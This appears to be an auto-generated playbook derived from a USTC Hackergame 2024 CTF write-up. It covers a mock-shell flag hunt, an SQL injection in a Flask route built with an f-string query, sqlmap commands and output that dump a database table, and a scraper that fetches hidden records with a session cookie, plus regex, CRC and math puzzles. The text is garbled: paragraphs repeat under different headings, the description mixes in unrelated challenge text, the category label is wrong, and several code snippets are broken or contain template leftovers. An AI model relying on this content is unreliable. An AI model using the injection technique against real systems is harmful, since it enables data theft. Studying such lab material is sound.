# 签到

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2115C6B3BC1C18AF`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: players/ElvinS/wp.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/ElvinS/wp.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

你们的生活到底真的假的呀？每天要么就是看漫展看偶像看 live 喝酒吃烧烤，要么就是这里那里旅游。阵容一宣，说冲就冲，群一拉，机票一买，钱就像大风刮来的，时间好像一直有。c\*\*4 你们也去，mu\*\*ca 你们也去，m\*\*o 你们也去，to\*ea\*i 你们也去。我怎么一天到晚都在上班啊，你们那到底是怎么弄的呀？教教我行不行 1. 照片拍摄的位置距离中科大的哪个校门更近？（格式：X校区Y门，均为一个汉字） 高德搜索“科里科气科大驿站”，既然是距离中科大哪个门最近，那肯定是科大站。答案为东校区西门。 2. 话说 Leo 酱上次出现在桁架上是……科大今年的 ACG 音乐会？活动日期我没记错的话是？（格式：YYYYMMDD） B站搜索“中科大ACG音乐会”，找到“中科大LEO动漫协会”账号，翻找动态发现： 答案为20240519。

## Concept

你们的生活到底真的假的呀？每天要么就是看漫展看偶像看 live 喝酒吃烧烤，要么就是这里那里旅游。阵容一宣，说冲就冲，群一拉，机票一买，钱就像大风刮来的，时间好像一直有。c\*\*4 你们也去，mu\*\*ca 你们也去，m\*\*o 你们也去，to\*ea\*i 你们也去。我怎么一天到晚都在上班啊，你们那到底是怎么弄的呀？教教我行不行 1. 照片拍摄的位置距离中科大的哪个校门更近？（格式：X校区Y门，均为一个汉字） 高德搜索“科里科气科大驿站”，既然是距离中科大哪个门最近，那肯定是科大站。答案为东校区西门。 2. 话说 Leo 酱上次出现在桁架上是……科大今年的 ACG 音乐会？活动日期我没记错的话是？（格式：YYYYMMDD） B站搜索“中科大ACG音乐会”，找到“中科大LEO动漫协会”账号，翻找动态发现： 答案为20240519。

## Objective

Reproduce the documented solution for 签到 and recover the flag.

## Prerequisites

- 1. you must come from USTC; 2. you must be interested in security!

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Checkin Again
- Checkin Again & Again
- 窥视未知
- 窥视未知 (command 2)

## Tools

sqlmap, curl, netcat, python, file, git, docker, pycryptodome

## Phases

### analysis: Checkin Again

上述命令中可以查看信息的还有env ls cat等指令。先看看env： 即得Flag 1。

Documented artifact:
ctfer@ustc-nebula:$ ~
env
PWD=<REDACTED_SECRET>
ARCH=loong-arch
NAME=Nebula-Dedicated-High-Performance-Workstation
OS=NixOS❄️
FLAG=<REDACTED_FLAG>
REQUIREMENTS=1. you must come from USTC; 2. you must be interested in security!

### analysis: Checkin Again & Again

ez。

Documented artifact:
ctfer@ustc-nebula:~ $ ls -la
.flag
.oh-you-found-it/
Awards
Members
Welcome-to-USTC-Nebula-s-Homepage/
and-We-are-Waiting-for-U/

ctfer@ustc-nebula:~ $ cat .flag
<REDACTED_FLAG>

### analysis: 窥视未知

为什么先写第二小问？因为我先做出第二小问。 下载题目附件，打开main.py，一眼大开门： 有过滤吗？ 哥们！！（原子吐息）上sqlmap，干他！ 抓包！ 上map！ 因为这个题目使用的数据库是SQLite，是脱不出库名的，我们直接脱表 脱字段 发现有shown字段。那就肯定有展示的和没展示的。把shown和id连带着脱下来： 哥们！！！库脱下来了！！查数据！ 访问/view?conversation_id=cb30e667-1ba7-4863-a9c9-8773dfaac619，拉到页面最底部即可获得flag。

```python
@app.route("/view")
def view():
    conversation_id = request.args.get("conversation_id")
    results = execute_query(f"select title, contents from messages where id = '{conversation_id}'")
    return render_template("view.html", message=Message(None, results[0], results[1]))
```

**Expected:** $ ... --tables
[17:57:12] [INFO] fetching tables for database: 'SQLite_masterdb'

[1 table]
+----------+
| messages |
+----------+
...
$ ... -T 'messages' --columns
[17:58:33] [INFO] fetching columns for table 'messages' 
Database: 
Table: messages
[4 columns]
+----------+---------+
| Column   | Type    |
+----------+---------+
| contents | text    |
| id       | text    |
| shown    | boolean |
| title    | text    |
+----------+---------+
...
$ ... -T 'messages' -C 'id,shown' --dump
[18:00:57] [INFO] table 'SQLite_masterdb.messages' dumped to CSV file '/path/to/messages.csv'

### analysis: 窥视未知 (command 2)

为什么先写第二小问？因为我先做出第二小问。 下载题目附件，打开main.py，一眼大开门： 有过滤吗？ 哥们！！（原子吐息）上sqlmap，干他！ 抓包！ 上map！ 因为这个题目使用的数据库是SQLite，是脱不出库名的，我们直接脱表 脱字段 发现有shown字段。那就肯定有展示的和没展示的。把shown和id连带着脱下来： 哥们！！！库脱下来了！！查数据！ 访问/view?conversation_id=cb30e667-1ba7-4863-a9c9-8773dfaac619，拉到页面最底部即可获得flag。

```python
# database.py
import sqlite3

def execute_query(s: str, fetch_all: bool = False):
    conn = sqlite3.connect("file:/tmp/data.db?mode=ro", uri=True)
    cur = conn.cursor()
    res = cur.execute(s)
    if fetch_all:
        return res.fetchall()
    else:
        return res.fetchone()
```

**Expected:** $ ... --tables
[17:57:12] [INFO] fetching tables for database: 'SQLite_masterdb'

[1 table]
+----------+
| messages |
+----------+
...
$ ... -T 'messages' --columns
[17:58:33] [INFO] fetching columns for table 'messages' 
Database: 
Table: messages
[4 columns]
+----------+---------+
| Column   | Type    |
+----------+---------+
| contents | text    |
| id       | text    |
| shown    | boolean |
| title    | text    |
+----------+---------+
...
$ ... -T 'messages' -C 'id,shown' --dump
[18:00:57] [INFO] table 'SQLite_masterdb.messages' dumped to CSV file '/path/to/messages.csv'

### analysis: 窥视未知 (command 3)

为什么先写第二小问？因为我先做出第二小问。 下载题目附件，打开main.py，一眼大开门： 有过滤吗？ 哥们！！（原子吐息）上sqlmap，干他！ 抓包！ 上map！ 因为这个题目使用的数据库是SQLite，是脱不出库名的，我们直接脱表 脱字段 发现有shown字段。那就肯定有展示的和没展示的。把shown和id连带着脱下来： 哥们！！！库脱下来了！！查数据！ 访问/view?conversation_id=cb30e667-1ba7-4863-a9c9-8773dfaac619，拉到页面最底部即可获得flag。

```bash
curl 'https://chal01-q45kxsw2.hack-challenge.lug.ustc.edu.cn:8443/view?conversation_id=76c4d252-ddad-48cf-ae64-3b0dd5f973db' \
  -H 'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7' \
  -H 'Accept-Language: zh,en-US;q=0.9,en;q=0.8,zh-CN;q=0.7' \
  -H 'Cache-Control: no-cache' \
  -H 'Connection: keep-alive' \
  -H 'Cookie: _ga=GA1.1.1498233831.1719196175; _ga_Q8WSZQS8E1=GS1.1.1730476974.5.0.1730476982.52.0.1779972184; _ga_R7BPZT6779=GS1.1.1731134815.10.1.1731135175.60.0.794122736; session=YuShengJun' \
  -H 'DNT: 1' \
  -H 'Pragma: no-cache' \
  -H 'Referer: https://chal01-q45kxsw2.hack-challenge.lug.ustc.edu.cn:8443/list' \
  -H 'Sec-Fetch-Dest: document' \
  -H 'Sec-Fetch-Mode: navigate' \
  -H 'Sec-Fetch-Site: same-origin' \
  -H 'Sec-Fetch-User: ?1' \
  -H 'Upgrade-Insecure-Requests: 1' \
  -H 'User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{target_ip} Safari/537.36' \
  -H 'sec-ch-ua: "Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"' \
  -H 'sec-ch-ua-mobile: ?0' \
  -H 'sec-ch-ua-platform: "Linux"'
```

**Expected:** $ ... --tables
[17:57:12] [INFO] fetching tables for database: 'SQLite_masterdb'

[1 table]
+----------+
| messages |
+----------+
...
$ ... -T 'messages' --columns
[17:58:33] [INFO] fetching columns for table 'messages' 
Database: 
Table: messages
[4 columns]
+----------+---------+
| Column   | Type    |
+----------+---------+
| contents | text    |
| id       | text    |
| shown    | boolean |
| title    | text    |
+----------+---------+
...
$ ... -T 'messages' -C 'id,shown' --dump
[18:00:57] [INFO] table 'SQLite_masterdb.messages' dumped to CSV file '/path/to/messages.csv'

### analysis: 千里挑一

小 Q 看着这些聊天记录，突然发现里面好像有 flag…… 那就藏在剩下的聊天记录里。直接写爬虫开爬。 结束。

```python
import pandas as pd
import requests

# CSV文件路径
csv_file_path = '/path/to/messages.csv'

# 目标URL的基础部分
base_url = 'https://chal01-q45kxsw2.hack-challenge.lug.ustc.edu.cn:8443/view?conversation_id='

# HTTP头部信息
headers = {
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
    'Accept-Encoding': 'gzip, deflate, br, zstd',
    'Accept-Language': 'zh,en-US;q=0.9,en;q=0.8,zh-CN;q=0.7',
    'Cache-Control': 'no-cache',
    'Connection': 'keep-alive',
    'Cookie': '_ga=GA1.1.1498233831.1719196175; _ga_Q8WSZQS8E1=GS1.1.1730476974.5.0.1730476982.52.0.1779972184; _ga_R7BPZT6779=GS1.1.1731134815.10.1.1731135175.60.0.794122736; session=YuShengJun',
    'DNT': '1',
    'Host': 'chal01-q45kxsw2.hack-challenge.lug.ustc.edu.cn:8443',
    'Pragma': 'no-cache',
    'Referer': 'https://chal01-q45kxsw2.hack-challenge.lug.ustc.edu.cn:8443/list',
    'Sec-Fetch-Dest': 'document',
    'Sec-Fetch-Mode': 'navigate',
    'Sec-Fetch-Site': 'same-origin',
    'Sec-Fetch-User': '?1',
    'Upgrade-Insecure-Requests': '1',
    'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{target_ip} Safari/537.36',
    'sec-ch-ua': '"Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Linux"'
}

# 读取CSV文件
df = pd.read_csv(csv_file_path)

# 检查每个ID
for index, row in df.iterrows():
    conversation_id = str(row['id'])
    url = base_url + conversation_id
    response = requests.get(url, headers=headers)
    
    # 检查响应中是否包含以flag{开头，以}结尾的字符串
    if '<REDACTED_FLAG>' in response.text:
        flag_start = response.text.find('<REDACTED_FLAG>', flag_start)
        flag = response.text[flag_start:flag_end+1]
        print(f'Found flag for ID {conversation_id}: {flag}')
```

**Expected:** [Running] python -u "/home/elvinstarry/Documents/go/src/tempCodeRunnerFile.python"
Found flag for ID d3c4ad84-2404-401a-8e4e-df71804956a9: <REDACTED_FLAG>
Found flag for ID cb30e667-1ba7-4863-a9c9-8773dfaac619: <REDACTED_FLAG>

[Done] exited with code=null in 124.08 seconds

### analysis: Medium

需要我们对一段二进制字符串进行匹配。这段二进制对应的十进制数字的取模13为0。可以构造一个DFA实现这一点： 状态集合是 $Q = \{0, 1, 2, ..., 12\}$ ，代表除以13的所有余数 字母表是 $\sum = \{0, 1\}$ ，即二进制数字 转移函数 初始状态为 $q_0 = 0$ ；接受状态 $F = \{0\}$ ，代表可被13整除。 然后使用状态消除法生成正则表达式即可。 但是我不喜欢造轮子，经过一番寻找，在外网找到了一位大佬在2007年发的一篇博客，给出了使用DFA和状态消除法达到上述目的的Haskell代码。不过2007年的代码到现在已有兼容问题，做一些修改后正常运行了。修改后的代码已上传到Glot.IO Snippet：https://glot.io/snippets/h1mudpsx58 使用生成的正则表达式提交即获得Flag 2。

```python
for i in range(num_tests):
    expected_result = (i % 2 == 0)
    while True:
        t = random.randint(0, 2**64)  # random number for testing
        # ...
        elif difficulty == 2:
            test_string = bin(t)[2:]  # binary
            if (t % 13 == 0) == expected_result:  # mod 13
                break
# ...
```

### analysis: Medium (command 2)

需要我们对一段二进制字符串进行匹配。这段二进制对应的十进制数字的取模13为0。可以构造一个DFA实现这一点： 状态集合是 $Q = \{0, 1, 2, ..., 12\}$ ，代表除以13的所有余数 字母表是 $\sum = \{0, 1\}$ ，即二进制数字 转移函数 初始状态为 $q_0 = 0$ ；接受状态 $F = \{0\}$ ，代表可被13整除。 然后使用状态消除法生成正则表达式即可。 但是我不喜欢造轮子，经过一番寻找，在外网找到了一位大佬在2007年发的一篇博客，给出了使用DFA和状态消除法达到上述目的的Haskell代码。不过2007年的代码到现在已有兼容问题，做一些修改后正常运行了。修改后的代码已上传到Glot.IO Snippet：https://glot.io/snippets/h1mudpsx58 使用生成的正则表达式提交即获得Flag 2。

Documented artifact:
\delta(q,0) = (2q) \mod{13}

### analysis: Medium (command 3)

需要我们对一段二进制字符串进行匹配。这段二进制对应的十进制数字的取模13为0。可以构造一个DFA实现这一点： 状态集合是 $Q = \{0, 1, 2, ..., 12\}$ ，代表除以13的所有余数 字母表是 $\sum = \{0, 1\}$ ，即二进制数字 转移函数 初始状态为 $q_0 = 0$ ；接受状态 $F = \{0\}$ ，代表可被13整除。 然后使用状态消除法生成正则表达式即可。 但是我不喜欢造轮子，经过一番寻找，在外网找到了一位大佬在2007年发的一篇博客，给出了使用DFA和状态消除法达到上述目的的Haskell代码。不过2007年的代码到现在已有兼容问题，做一些修改后正常运行了。修改后的代码已上传到Glot.IO Snippet：https://glot.io/snippets/h1mudpsx58 使用生成的正则表达式提交即获得Flag 2。

Documented artifact:
\delta(q,1) = (2q+1) \mod{13}

### analysis: B

除了像A一样还原出代码外，我们还注意到代码第7行的CRC多项式已被惜字如金化： 对于CRC多项式的逆推已有现成工程：https://reveng.sourceforge.io/ ，现在仍在活跃更新。但对于hash函数的逆推，注意到： 后经群内掌管惜字如金的神介绍，Wolfram Cloud可以提供算力。以后试试。 对此题有兴趣的可以看看官方writeup。

```python
def crc(input: bytes) -> int:                                                   
    poly, poly_degree = 'B', 48 
    assert len(poly) == poly_degree + 1 and poly[0] == poly[poly_degree] == 'B' 
    flip = sum(['b', 'B'].index(poly[i + 1]) > 1) ^ (flip if digest & 1 == 1 else 0)           
    return digest ^ (1  bytes:                                                
    digest = crc(input)                                                         
    u2, u1, u0 = 0xdbeEaed4cF43, 0xFDFECeBdeeD9, 0xB7E85A4E5Dcd                 
    assert (u2, u1, u0) == (241818181881667, 279270832074457, 202208575380941)  
    digest = (digest * (digest * u2 + u1) + u0) % (1 << 48)                     
    return digest.to_bytes(48 // 8, 'little')
```

### analysis: B (command 2)

除了像A一样还原出代码外，我们还注意到代码第7行的CRC多项式已被惜字如金化： 对于CRC多项式的逆推已有现成工程：https://reveng.sourceforge.io/ ，现在仍在活跃更新。但对于hash函数的逆推，注意到： 后经群内掌管惜字如金的神介绍，Wolfram Cloud可以提供算力。以后试试。 对此题有兴趣的可以看看官方writeup。

Documented artifact:
\<REDACTED_FLAG> = (crc \times (crc \times u2 + u1) + u0 ) \<REDACTED_FLAG>)}

### analysis: Easy

注意力惊人 你需要用优雅的方式来证明 $\pi$ 大于等于一个有理数 $\frac{p}{q}$。 具体来说就是只使用整数和加减乘除幂运算构造一个简单函数 $ f(x) $，使得这个函数在[0,1]区间上取值均大于等于 0，并且 $f(x)$ 在 [0,1] 区间上的定积分（显然大于等于 0）刚好等于 $\pi-\frac{p}{q}$ 。 给定题目（证明 $\pi-\frac{p}{q}$ ），你提交的证明只需要包含函数 $f(x)$ 。 要优雅：函数字符串有长度限制， 要显然：SymPy 能够快速计算这个函数的定积分，并验证[0,1]上的非负性。 注：解决这道题不需要使用商业软件，只使用 SymPy 也是可以的。 对于难度0，验证器内已给出示例解答：4*((1-x2)(1/2)-(1-x))，即 注意到 $y = 4\<REDACTED_FLAG>$ 中 $x \in [0,1]，y > 0$ ，故它描述了一个单位圆 $x^2+y^2=1$ 在第一象限的部分。所以

Documented artifact:
4\<REDACTED_FLAG>-(1-x)

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `players/ElvinS/wp.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/players/ElvinS/wp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
